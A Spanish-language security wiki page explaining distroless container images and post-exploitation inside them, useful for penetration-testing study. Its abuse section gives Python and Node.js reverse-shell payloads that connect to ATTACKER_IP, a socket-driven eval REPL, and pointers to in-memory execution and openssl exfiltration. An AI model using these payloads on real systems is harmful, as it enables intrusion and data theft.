# <span class="translation-source-anchor" id="distroless-containers"></span>Contenedores distroless

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Descripción general

Una imagen de contenedor **distroless** incluye los **componentes de ejecución mínimos necesarios para ejecutar una aplicación específica**, y elimina intencionadamente las herramientas habituales de una distribución, como los gestores de paquetes, los shells y los grandes conjuntos de utilidades genéricas de espacio de usuario. En la práctica, las imágenes distroless suelen contener solo el binario o el entorno de ejecución de la aplicación, sus bibliotecas compartidas, los paquetes de certificados y una estructura de sistema de archivos muy reducida. <sup>[[1]](#references)</sup>

La idea no es que distroless sea un nuevo mecanismo primitivo de aislamiento del kernel. Distroless es una **estrategia de diseño de imágenes**. Cambia lo que está disponible **dentro** del sistema de archivos del contenedor, no la forma en que el kernel lo aísla. Esta distinción importa, porque distroless refuerza el entorno principalmente al reducir lo que un atacante puede usar después de conseguir ejecutar código. No reemplaza los espacios de nombres, seccomp, las capacidades, AppArmor, SELinux ni ningún otro mecanismo de aislamiento en tiempo de ejecución.

## <span class="translation-source-anchor" id="why-distroless-exists"></span>Por qué existe distroless

Las imágenes distroless se usan principalmente para reducir:

- el tamaño de la imagen
- la complejidad operativa de la imagen
- la cantidad de paquetes y binarios que podrían contener vulnerabilidades
- la cantidad de herramientas de postexplotación disponibles por defecto para un atacante

Por eso las imágenes distroless son populares en los despliegues de aplicaciones de producción. Un contenedor que no contiene ningún shell ni gestor de paquetes y casi ninguna herramienta genérica suele ser más fácil de gestionar desde el punto de vista operativo y más difícil de aprovechar de forma interactiva tras una vulneración.

Algunos ejemplos de familias de imágenes conocidas de estilo distroless son:

- las imágenes distroless de Google <sup>[[1]](#references)</sup>
- las imágenes reforzadas y mínimas de Chainguard <sup>[[2]](#references)</sup>

Comprueba la etiqueta exacta de la imagen para verificar si una carga de trabajo dispone de un shell. Las [imágenes de depuración Google Distroless](https://github.com/GoogleContainerTools/distroless#debug-images), incluidas las variantes `:debug` y `:debug-nonroot`, incluyen un shell de BusyBox. Reserva esas variantes para la resolución de problemas y elige la imagen correspondiente que no sea de depuración para las cargas de trabajo de producción que deban ejecutarse sin shell.

## <span class="translation-source-anchor" id="what-distroless-does-not-mean"></span>Qué no significa distroless

Un contenedor distroless **no es**:

- automáticamente sin privilegios de root
- automáticamente sin privilegios
- automáticamente de solo lectura
- protegida automáticamente por seccomp, AppArmor o SELinux
- automáticamente a salvo de escapes del contenedor

Aun así, es posible ejecutar una imagen distroless con `--privileged`, compartir espacios de nombres del host, usar montajes bind peligrosos o montar un socket del entorno de ejecución. En ese escenario, la imagen puede ser mínima, pero el contenedor puede seguir siendo catastróficamente inseguro. Distroless cambia la **superficie de ataque del espacio de usuario**, no el **límite de confianza del kernel**.

## <span class="translation-source-anchor" id="typical-operational-characteristics"></span>Características operativas típicas

Cuando vulneras un contenedor distroless, lo primero que sueles notar es que las suposiciones habituales dejan de ser válidas. Puede que no haya `sh`, ni `bash`, ni `ls`, ni `id`, ni `cat`, y a veces ni siquiera un entorno basado en libc que se comporte como espera tu método habitual de trabajo. Esto afecta tanto a la ofensiva como a la defensa, porque la falta de herramientas hace que la depuración, la respuesta a incidentes y la postexplotación sean diferentes.

Los patrones más comunes son:

- el entorno de ejecución de la aplicación existe, pero poco más
- las cargas útiles basadas en shell fallan porque no hay ningún shell
- los comandos breves habituales de enumeración fallan porque faltan los binarios auxiliares
- también suelen estar presentes protecciones del sistema de archivos, como un sistema de archivos raíz de solo lectura o `noexec` en ubicaciones tmpfs con permisos de escritura

Esa combinación es lo que suele llevar a hablar de «armar distroless».

## <span class="translation-source-anchor" id="distroless-and-post-exploitation"></span>Distroless y postexplotación

El principal desafío ofensivo en un entorno distroless no siempre es la RCE inicial. A menudo, lo importante es lo que viene después. Si la carga de trabajo vulnerada permite ejecutar código en un entorno de ejecución de un lenguaje como Python, Node.js, Java o Go, quizá puedas ejecutar lógica arbitraria, pero no mediante los flujos de trabajo habituales centrados en el shell, comunes en otros objetivos Linux.

Eso significa que la postexplotación suele tomar uno de estos tres rumbos:

1. **Usar directamente el entorno de ejecución del lenguaje existente** para enumerar el entorno, abrir sockets, leer archivos o preparar cargas útiles adicionales.
2. **Cargar tus propias herramientas en memoria** si el sistema de archivos es de solo lectura o las ubicaciones con permisos de escritura están montadas como `noexec`.
3. **Abusar de los binarios existentes que ya están en la imagen** si la aplicación o sus dependencias incluyen algo inesperadamente útil.

## <span class="translation-source-anchor" id="abuse"></span>Uso indebido

### <span class="translation-source-anchor" id="enumerate-the-runtime-you-already-have"></span>Enumera el runtime que ya tienes

En muchos contenedores distroless no hay un shell, pero sí un runtime de aplicación. Si el objetivo es un servicio de Python, Python está disponible. Si el objetivo es Node.js, Node está disponible. Eso suele proporcionar suficiente funcionalidad para enumerar archivos, leer variables de entorno, abrir shells inversos y preparar la ejecución en memoria sin invocar nunca `/bin/sh`.

Un ejemplo sencillo con Python:

```bash
python3 - <<'PY'
import os, socket, subprocess
print("uid", os.getuid())
print("cwd", os.getcwd())
print("env keys", list(os.environ)[:20])
print("root files", os.listdir("/")[:30])
PY
```

Un ejemplo sencillo con Node.js:

```bash
node -e 'const fs=require("fs"); console.log(process.getuid && process.getuid()); console.log(fs.readdirSync("/").slice(0,30)); console.log(Object.keys(process.env).slice(0,20));'
```

Impact:

- recuperación de variables de entorno, que a menudo incluyen credenciales o endpoints de servicios
- enumeración del sistema de archivos sin `/bin/ls`
- identificación de rutas con permisos de escritura y secretos montados

### <span class="translation-source-anchor" id="interactive-runtime-without-binsh"></span>Runtime interactivo sin `/bin/sh`

Si la imagen no contiene `sh` ni `bash`, falla el shell inverso clásico basado en shell. En ese caso, expón una sesión interactiva en el runtime del lenguaje instalado en lugar de iniciar un shell inexistente.

Por ejemplo, esta carga útil de Python redirige una consola interactiva de Python a través de un socket:

```bash
python3 - <<'PY'
import code, socket, sys
s = socket.create_connection(("ATTACKER_IP", 4444))
stream = s.makefile("rw", buffering=1)
sys.stdin = sys.stdout = sys.stderr = stream
code.interact(local=globals())
PY
```

El enfoque equivalente en Node.js puede evaluar JavaScript recibido a través de un socket. Es un REPL de JavaScript, no un shell del sistema operativo; las operaciones de sistema de archivos, procesos y red deben realizarse mediante las API de Node:

```bash
node -e 'const net=require("net");const s=net.connect(4444,"ATTACKER_IP");s.on("data",d=>{try{s.write(String(eval(d.toString()))+"\n")}catch(e){s.write(String(e)+"\n")}});'
```

Ambos ejemplos requieren conectividad saliente y un intérprete disponible, y ambos solo proporcionan la funcionalidad que expone ese intérprete.

Si la imagen incluye inesperadamente `/bin/sh`, las cargas útiles clásicas de shell asistidas por intérprete siguen siendo útiles. Se muestran por separado porque no son realmente independientes del shell:

```bash
# Python plus an existing /bin/sh
python3 - <<'PY'
import os, pty, socket
s = socket.create_connection(("ATTACKER_IP", 4444))
for fd in (0, 1, 2):
    os.dup2(s.fileno(), fd)
pty.spawn("/bin/sh")
PY

# Node.js plus an existing /bin/sh
node -e 'const net=require("net"),cp=require("child_process");const s=net.connect(4444,"ATTACKER_IP",()=>{const p=cp.spawn("/bin/sh",[]);s.pipe(p.stdin);p.stdout.pipe(s);p.stderr.pipe(s);});'
```

El patrón antiguo de bucle de comandos de Python también es útil cuando existe `/bin/sh`, pero resulta incómodo usar una PTY interactiva. Se conserva aquí y se explicita su dependencia real: `subprocess.run(..., shell=True)` invoca el shell del sistema y, por tanto, **no** es una técnica que prescinda del shell.

```bash
python3 -c '
import subprocess
while True:
    cmd = input("sh> ")
    if cmd.strip() in ("exit", "quit"):
        break
    result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    print(result.stdout, end="")
    print(result.stderr, end="")
'
```

### <span class="translation-source-anchor" id="full-example-no-shell-python-command-loop"></span>Ejemplo completo: bucle de comandos de Python sin shell

Si la imagen tiene Python pero no tiene ningún shell, un REPL local de Python puede seguir permitiendo inspeccionar el sistema de archivos, el entorno y la red:

```bash
python3 - <<'PY'
namespace = {}
while True:
    source = input("py> ")
    if source.strip() in ("exit", "quit"):
        break
    try:
        result = eval(source, namespace)
        if result is not None:
            print(repr(result))
    except SyntaxError:
        exec(source, namespace)
PY
```

Este bucle no invoca `/bin/sh`. Evalúa expresiones e instrucciones de Python directamente, por lo que las operaciones deben usar las API de Python en lugar de comandos de shell. Dentro de esa limitación, aún puede proporcionar gran parte de la funcionalidad de un shell básico: enumerar el sistema de archivos y el entorno, acceder a datos, realizar actividades de red y preparar cargas útiles adicionales mediante el runtime instalado.

### <span class="translation-source-anchor" id="in-memory-tool-execution"></span>Ejecución de herramientas en memoria

Las imágenes distroless suelen combinarse con:

- `readOnlyRootFilesystem: true`
- tmpfs con permisos de escritura pero `noexec`, como `/dev/shm`
- falta de herramientas de gestión de paquetes

Esa combinación hace que los flujos de trabajo clásicos de «descargar el binario al disco y ejecutarlo» no sean fiables. En esos casos, las técnicas de ejecución en memoria se convierten en la principal alternativa.

La página específica para eso es:

{{#ref}}
../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

Las técnicas más relevantes son:

- `memfd_create` + `execve` mediante entornos de ejecución de scripting <sup>[[4]](#references)</sup>
- DDexec / EverythingExec
- memexec
- memdlopen

En un servicio de Python, Node.js o PHP, el punto de entrada puede ser un fallo de la aplicación, como una inyección de plantillas, una contaminación de prototipos o una evaluación insegura. Si permite ejecutar código dentro del proceso, una técnica con `/proc/self/mem` puede ejecutar un cargador sin necesidad de un shell ni de un archivo ejecutable en el disco. Esto sigue siendo ejecución con la identidad del proceso del contenedor; para escapar del contenedor hace falta una vulnerabilidad independiente en el entorno de ejecución o en el límite del host. Consulta las [técnicas de solo lectura/noexec/distroless](../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/README.md) para conocer los requisitos previos.

### <span class="translation-source-anchor" id="existing-binaries-already-in-the-image"></span>Binarios existentes en la imagen

Algunas imágenes distroless todavía contienen binarios necesarios para las operaciones que pueden resultar útiles tras una vulneración. Un ejemplo observado con frecuencia es `openssl`, porque algunas aplicaciones lo necesitan para tareas relacionadas con la criptografía o TLS.

Un patrón de búsqueda rápido es:

```bash
find / -type f \( -name openssl -o -name busybox -o -name wget -o -name curl \) 2>/dev/null
```

Si `openssl` está presente, puede servir para:

- conexiones TLS salientes
- exfiltrar datos a través de un canal de salida permitido
- preparar datos de carga útil mediante bloques codificados o cifrados

El uso indebido concreto depende de lo que esté instalado, pero la idea general es que distroless no significa «ninguna herramienta en absoluto», sino «muchas menos herramientas que en una imagen de distribución normal».

## <span class="translation-source-anchor" id="checks"></span>Comprobaciones

El objetivo de estas comprobaciones es determinar si la imagen es realmente distroless en la práctica y qué binarios del entorno de ejecución o auxiliares siguen disponibles para la fase posterior a la explotación.

```bash
find / -maxdepth 2 -type f 2>/dev/null | head -n 100          # Very small rootfs is common in distroless images
which sh bash ash busybox python python3 node java 2>/dev/null   # Identify which runtime or shell primitives exist
cat /etc/os-release 2>/dev/null                                # Often missing or minimal
mount | grep -E ' /( |$)|/dev/shm'                             # Check for read-only rootfs and writable tmpfs
```

Qué resulta interesante aquí:

- Si no hay ningún shell, pero está presente un entorno de ejecución como Python o Node, la fase posterior a la explotación debería pasar a la ejecución dirigida por el entorno de ejecución.
- Si el sistema de archivos raíz es de solo lectura y `/dev/shm` se puede escribir, pero tiene `noexec`, las técnicas de ejecución en memoria cobran mucha más relevancia.
- Si existen binarios auxiliares como `openssl`, `busybox` o `java`, pueden ofrecer suficiente funcionalidad para facilitar el acceso.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Valores predeterminados del entorno de ejecución

| Estilo de imagen/plataforma | Estado predeterminado | Comportamiento habitual | Formas habituales de debilitarlo manualmente |
| --- | --- | --- | --- |
| Imágenes de estilo distroless de Google | Espacio de usuario mínimo por diseño | Sin shell ni gestor de paquetes; solo dependencias de la aplicación o del entorno de ejecución | añadir capas de depuración, shells sidecar, copiar busybox o herramientas |
| Imágenes mínimas de Chainguard | Espacio de usuario mínimo por diseño | Superficie de paquetes reducida, a menudo centrada en un entorno de ejecución o servicio | usar `:latest-dev` o variantes de depuración, copiar herramientas durante la compilación |
| Cargas de trabajo de Kubernetes que usan imágenes distroless | Depende de la configuración del Pod | Distroless solo afecta al espacio de usuario; la postura de seguridad del Pod sigue dependiendo de la especificación del Pod y de los valores predeterminados del entorno de ejecución | añadir contenedores de depuración efímeros, montajes del host o ajustes de Pod con privilegios |
| Docker / Podman ejecutando imágenes distroless | Depende de las opciones de ejecución | Sistema de archivos mínimo, pero la seguridad del entorno de ejecución sigue dependiendo de las opciones y de la configuración del daemon | `--privileged`, uso compartido de espacios de nombres del host, montajes del socket del entorno de ejecución, montajes de enlace del host con permisos de escritura |

La idea clave es que distroless es una **propiedad de la imagen**, no una protección del entorno de ejecución. Su valor reside en reducir lo que está disponible dentro del sistema de archivos después de una intrusión. Las compilaciones de varias etapas son una forma habitual de evitar que las herramientas de compilación lleguen a la imagen final. <sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="related-pages"></span>Páginas relacionadas

Para las evasiones del sistema de archivos y la ejecución desde memoria que suelen necesitarse en entornos distroless:

{{#ref}}
../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

Para los abusos del entorno de ejecución de contenedores, los sockets y los montajes que también afectan a las cargas de trabajo distroless:

{{#ref}}
runtime-api-and-daemon-exposure.md
{{#endref}}

{{#ref}}
sensitive-host-mounts.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [GoogleContainerTools - Imágenes de contenedor Distroless](https://github.com/GoogleContainerTools/distroless)
- [2] [Documentación de Chainguard Images](https://edu.chainguard.dev/chainguard/chainguard-images/)
- [3] [Docker Docs - Multi-stage builds](https://docs.docker.com/build/building/multi-stage/)
- [4] [`memfd_create(2)` - Página del manual de Linux](https://man7.org/linux/man-pages/man2/memfd_create.2.html)

{{#include ../../../banners/hacktricks-training.md}}
